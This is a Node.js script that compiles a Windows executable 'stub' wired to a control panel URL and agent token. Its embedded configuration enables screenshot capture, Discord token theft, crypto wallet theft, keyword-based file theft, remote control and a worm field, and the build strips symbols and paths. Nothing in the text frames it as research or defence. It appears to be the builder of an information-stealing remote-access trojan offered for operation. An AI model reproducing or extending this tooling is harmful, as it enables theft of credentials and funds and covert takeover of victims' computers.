import "dotenv/config";
import { spawn } from "node:child_process";
import { mkdir } from "node:fs/promises";
import path from "node:path";
import { PrismaClient } from "@prisma/client";

/** Builds a live test client that registers against a deployed panel (PANEL_URL). */
const db = new PrismaClient();
const user = await db.user.findUniqueOrThrow({ where: { email: process.env.DEMO_EMAIL || "demo@emerald.dev" } });
const panelUrl = (process.env.PANEL_URL || process.env.APP_URL || "http://localhost:3000").replace(/\/$/, "");

const config = {
  panelUrl,
  token: user.agentToken,
  buildId: "",
  version: "1.5.7",
  modules: {
    system_info: { enabled: true },
    screenshot: { enabled: true },
    discord_tokens: { enabled: true },
    crypto_wallets: { enabled: true },
    keyword_files: { enabled: true },
    remote_control: { enabled: true },
  },
  worm: [],
};
const configB64 = Buffer.from(JSON.stringify(config)).toString("base64");

const outDir = path.resolve(".storage", "test");
await mkdir(outDir, { recursive: true });
const out = path.join(outDir, `LiveTest.exe`);

const args = [
  "build", "-mod=vendor", "-trimpath",
  "-ldflags",
  ["-s", "-w", `-X main.panelURL=${panelUrl}`, `-X main.agentToken=${user.agentToken}`, `-X main.configB64=${configB64}`].join(" "),
  "-o", out, ".",
];

console.log(`Building test client for ${panelUrl} …`);
const child = spawn(process.env.GO_BIN || "go", args, { cwd: path.resolve("stub", "windows"), stdio: "inherit" });
child.on("close", async (code) => {
  await db.$disconnect();
  if (code === 0) console.log(`\nLive test client: ${out}\nStart it, then open ${panelUrl}/remote`);
  process.exit(code ?? 1);
});
